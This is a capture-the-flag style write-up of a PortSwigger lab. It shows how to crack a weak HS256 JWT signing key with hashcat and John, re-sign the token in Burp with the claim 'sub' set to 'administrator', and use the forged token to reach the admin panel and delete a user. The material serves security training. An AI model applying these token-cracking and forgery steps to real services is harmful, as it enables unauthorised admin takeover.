# JWT Authentication Bypass via Weak Signing Key

https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-weak-signing-key

https://github.com/wallarm/jwt-secrets/blob/master/jwt.secrets.list

- Vulnerability Type: Weak / guessable HMAC secret (`HS256`)

- Impact: Token forgery → privilege escalation → admin takeover


## High-Level Attack Flow

### JWT signed with HS256

- Weak shared secret

- Secret brute-forced offline

- Attacker can re-sign tokens

- Full control over JWT claims

- Admin access

## Step-by-Step Breakdown

### Identify JWT-based auth

- After login, intercept:

```http
GET /my-account
```

> You see:

```http
Cookie: session=<JWT>
```

> This confirms:
> JWT is used as the **session**
> Algorithm is **HS256 (symmetric)**


### Confirm access control

- Change path in **Repeater**:

```text
/my-account → /admin
```

- Access denied

> Confirms `/admin` requires `administrator`


### Brute-force the signing key (offline)

#### Why this is possible

- HS256 uses **one shared secret**

- If the secret is weak → brute-forceable

- JWT verification happens **offline** (no rate limiting)

#### Using Hashcat

- Command:

```bash
hashcat -a 0 -m 16500 <JWT> jwt.secrets.list
```

> Result:

```text
<JWT>:secret1
```

> Secret key found:

```text
secret1
```


#### Using John (alternative)

```bash
john jwt.txt
```

- Output:

```text
secret1
```

> Confirms the signing key is trivial


### Generate a forged signing key (Burp)

#### Why this step matters

- Burp’s JWT editor expects a **JWK**, not raw text.


#### Steps

1. Base64-encode the secret

   ```text
   secret1 → c2VjcmV0MQ==
   ```

2. Go to:

   ```text
   Burp → JWT Editor Keys → New Symmetric Key
   ```

3. Click Generate

4. Replace:

```json
"k": "GENERATED_VALUE"
```

> with:

```json
"k": "c2VjcmV0MQ=="
```

5. Save the key

> You now possess the **real signing key** the server trusts.


### Modify and re-sign the JWT

#### Payload tampering

- In Repeater → **JSON Web Token** tab:

```json
"sub": "administrator"
```


#### Sign the token

- Click **Sign**

- Select your forged key

-  Enable **Don’t modify header**

- Confirm

- Token is now:

  - Cryptographically valid

  - Signed with the correct secret

  - Claiming to be `administrator`


### Access admin panel

- Send:

```http
GET /admin
```

- **Success:** Admin panel loads


#### Complete the lab

> Find:

```text
/admin/delete?username=carlos
```

Send the request → **Lab solved**


### Why This Works (Very Important)

#### The application:

- Uses **HS256** (shared secret)

- Uses a **weak key**

- Trusts JWT claims after verification

- Allows **offline brute-forcing**

- Once the secret is known:

> JWTs become **fully attacker-controlled**

## References

- [PortSwigger Web Security Academy — JWT authentication bypass via weak signing key](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-weak-signing-key)
- [RFC 7518 §3.2 — HMAC with SHA-2 Functions (key size requirements)](https://www.rfc-editor.org/rfc/rfc7518#section-3.2)
- [RFC 8725 §3.5 — Use appropriate algorithms and key sizes](https://www.rfc-editor.org/rfc/rfc8725#section-3.5)
- [PortSwigger Web Security Academy — JWT attacks](https://portswigger.net/web-security/jwt)
- [jwt_tool](https://github.com/ticarpi/jwt_tool)
- [hashcat — mode 16500, JWT](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [CWE-326 — Inadequate Encryption Strength](https://cwe.mitre.org/data/definitions/326.html)

---

## Related
- [[JWT-Authentication-Bypass-via-Flawed-Signature-Verification]] — sibling signature-bypass variant
- [[JWT-Authentication-Bypass-via-Unverified-Signature]] — sibling signature-bypass variant
- [[jwt_tool]] — crack the signing key and forge tokens
- [[JSON-Web-Tokens(JWT)]] — JWT fundamentals
- [[Authentication-Testing]] — broader auth-bypass testing
